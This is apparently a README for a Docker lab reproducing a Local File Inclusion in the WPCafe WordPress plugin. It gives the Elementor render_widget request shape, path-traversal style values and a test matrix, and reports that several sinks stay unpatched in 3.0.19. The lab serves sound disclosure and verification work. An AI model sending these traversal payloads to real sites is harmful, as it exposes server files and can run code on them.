# WPCafe LFI Lab — CVE-2026-75028

A reproducible Docker lab that demonstrates the Local File Inclusion in the
**WPCafe – Restaurant Menu, Online Food Ordering & Table Booking System** WordPress
plugin, and verifies which sinks were actually fixed in 3.0.19.

## Summary

An attacker with a low-privileged account (Contributor) can make the plugin
`include()` an attacker-controlled path by setting a widget "style" setting. The
Elementor AJAX `render_widget` action renders the widget server-side, so the
included file's output is reflected in the HTTP response — arbitrary local file
disclosure (and code execution for `.php` files already on disk, e.g. an uploaded
file).

| | |
|---|---|
| CVE | CVE-2026-75028 |
| Vulnerable | WPCafe <= 3.0.18 |
| Patched | WPCafe 3.0.19 |
| Class | Local File Inclusion (CWE-98) |
| Auth | Contributor (or any role that can edit its own post) + Elementor `render_widget` |
| Vector | `POST /wp-admin/admin-ajax.php` `action=elementor_ajax` → `render_widget` |

**Headline result of this lab:** the 3.0.19 patch only fixes the `wpc-menu`
(menus-list) sink. Two sibling paths that reach the same `include()` pattern —
`wpc-location-menu` and the tab widgets (`wpc-menu-tab`, `wpc-food-location`) —
are **still vulnerable in 3.0.19**.

## The vulnerable sinks

The include prefix is always
`<plugin_dir>/widgets/wpc-menus-list/style/{$style}.php` where
`<plugin_dir> = /var/www/html/wp-content/plugins/wp-cafe`.

| # | Sink | Widget | Setting | Fixed in 3.0.19? |
|---|---|---|---|---|
| A | `core/shortcodes/views/food-menu/food-list.php:53` | `wpc-menu` | `food_menu_style` | **Yes** — strict `in_array()` allow-list at 3.0.19 `food-list.php:49-50` |
| B | `core/shortcodes/views/food-menu/location-menu.php:28` | `wpc-location-menu` | `food_menu_style` | **No** — file is byte-identical in 3.0.18/3.0.19 |
| D | `core/shortcodes/template-functions.php:513` (3.0.18) / `:857` (3.0.19) | `wpc-menu-tab` | `food_tab_menu_style` | **No** |
| E | same as D | `wpc-food-location` | `food_tab_menu_style` | **No** |

3.0.19 allow-list (the real fix):

```php
$allowed_styles = [ 'style-1', 'style-2', 'style-3', 'style-4' ];
$style          = in_array( $style, $allowed_styles, true ) ? $style : 'style-1';
```

`Controls_Stack::sanitize_settings()` does **not** sanitize plain `SELECT` control
values, so the traversal string reaches `include()` unmodified.

## Lab layout

```
wpcafe-lab/
├── docker-compose.yml      # wp18 (3.0.18) :8018, wp19 (3.0.19) :8019, db
├── Dockerfile              # wordpress:php8.3-apache + wp-cli
├── initdb/01-create-dbs.sql
├── setup.sh                # in-container WP install / plugin + fixture seeding
├── up.sh                   # build, start, wait for core, seed, plant canary
├── trigger.sh              # login + Elementor render_widget request
├── run-tests.sh            # full test matrix -> ../evidence/wpc-lfi-*.log
└── README.md
```

- `wp18` → `http://127.0.0.1:8018` (bind-mounts `../wp-cafe-3.0.18`, read-only)
- `wp19` → `http://127.0.0.1:8019` (bind-mounts `../wp-cafe-3.0.19`, read-only)
- Installed automatically: WooCommerce, Elementor, WPCafe (active).
- Fixtures: product category `lab-menu`, 2 published products, contributor
  `labcontrib`, draft post `lfi-trigger-draft` owned by that contributor.

## Usage

```bash
cd wpcafe-lab
./up.sh          # build/start, install WP + plugins, seed fixtures, plant canary
./run-tests.sh   # run all 16 cases, write evidence/wpc-lfi-*.log + summary
```

Canary files planted at:

```
/tmp/wpc-canary.php                 (exact payload from the advisory, 9-deep traversal)
/var/www/html/tmp/wpc-canary.php    (6-deep traversal from the style dir)
```

Both contain `<?php echo "WPCAFE-LFI-CANARY";` so the included output is greppable.

Manual single shot:

```bash
./trigger.sh wp18 8018 wpc-menu \
  '{"food_menu_style":"../../../../../../tmp/wpc-canary"}' \
  /tmp/a1.log "A1 manual"
```

### Traversal depth

The include directory
`/var/www/html/wp-content/plugins/wp-cafe/widgets/wpc-menus-list/style/` is
**9 levels** below `/`:

- `../../../../../../tmp/wpc-canary` (6) → `/var/www/html/tmp/wpc-canary.php`
- `../../../../../../../tmp/wpc-canary` (9) → `/tmp/wpc-canary.php`

## Test matrix and results

`canary=1` means the LFI succeeded (response contained `WPCAFE-LFI-CANARY`).

| Case | Container | Widget | Payload | Expect | Result |
|---|---|---|---|---|---|
| A1 | wp18 (3.0.18) | `wpc-menu` | 6-deep | CANARY | **1** |
| A2 | wp19 (3.0.19) | `wpc-menu` | 6-deep | NO-CANARY | **0** |
| A3 | wp18 | `wpc-menu` | 9-deep `/tmp` | CANARY | **1** |
| A4 | wp19 | `wpc-menu` | 9-deep `/tmp` | NO-CANARY | **0** |
| C1 | wp18 | `wpc-menu` | `style-1` (control) | NO-CANARY | **0** |
| C2 | wp19 | `wpc-menu` | `style-1` (control) | NO-CANARY | **0** |
| B1 | wp18 | `wpc-location-menu` | 6-deep | CANARY | **1** |
| B2 | wp19 | `wpc-location-menu` | 6-deep | CANARY (unpatched) | **1** |
| B3 | wp18 | `wpc-location-menu` | 9-deep | CANARY | **1** |
| B4 | wp19 | `wpc-location-menu` | 9-deep | CANARY (unpatched) | **1** |
| D1 | wp18 | `wpc-menu-tab` | 6-deep | CANARY | **1** |
| D2 | wp19 | `wpc-menu-tab` | 6-deep | CANARY (unpatched) | **1** |
| D3 | wp18 | `wpc-menu-tab` | 9-deep | CANARY | **1** |
| D4 | wp19 | `wpc-menu-tab` | 9-deep | CANARY (unpatched) | **1** |
| E1 | wp18 | `wpc-food-location` | 6-deep | CANARY | **1** |
| E2 | wp19 | `wpc-food-location` | 6-deep | CANARY (unpatched) | **1** |

### Conclusions

- **A1/A3 vs A2/A4** — the `wpc-menu` LFI is confirmed on 3.0.18 and correctly
  blocked on 3.0.19 by the style allow-list.
- **B2/B4** — `wpc-location-menu` still includes an attacker-controlled path on
  3.0.19.
- **D2/D4, E2** — the tab widgets still include an attacker-controlled path on
  3.0.19.
- **C1/C2** — a legitimate style name produces no canary, proving the traversal
  (not normal rendering) causes the disclosure.

## Request shape

```
POST /wp-admin/admin-ajax.php
action=elementor_ajax
_nonce=<wp_create_nonce('elementor_ajax') compiled by a logged-in session>
editor_post_id=<a draft the session can edit>
actions={"0":{"action":"render_widget","data":{"data":{"elType":"widget","id":"aa00001","widgetType":"wpc-menu","settings":{"food_menu_style":"../../../../../../../tmp/wpc-canary"}}}}}
```

The permission gate is `current_user_can( 'edit_post', $editor_post_id )`, so the
Contributor's own draft is sufficient. Widgets are registered on `elementor/init`,
so `render_widget` is reachable from a plain authenticated AJAX request.

## Evidence

Per-case logs in `../evidence/`:

```
evidence/wpc-lfi-A1-wp18-menuslist-task-payload.log
evidence/wpc-lfi-B2-wp19-locationmenu-task-payload.log
evidence/wpc-lfi-D2-wp19-tabwidget-task-payload.log
evidence/wpc-lfi-summary.log      # all case results
```

Each log records the session/role, endpoint, nonce (truncated), `editor_post_id`,
widget/settings, HTTP status, canary count, and the raw response body.

## Remediation

- Upgrade WPCafe to a version that applies the allow-list to **all** include
  sinks, not only `food-list.php`; specifically `location-menu.php` and the
  `wpc-food-menu-tab` render path.
- Server-side hardening: reject `..`/absolute paths for style settings, or map
  style names to fixed files; run PHP with `open_basedir` restricting includes to
  the web root.

## Notes

- Source audit details live in `../wp-cafe-audit.md`.
- `../lab/`, `../poc/`, `../evidence/ev-*` and `../research.md` belong to unrelated
  prior CVEs (CVE-2026-87902 and CVE-2026-32475) and are not used by this lab.
- `up.sh` waits until the base image finishes copying WordPress core before
  proceeding; if that copy was interrupted, the script falls back to a forced
  `tar` copy from `/usr/src/wordpress`.
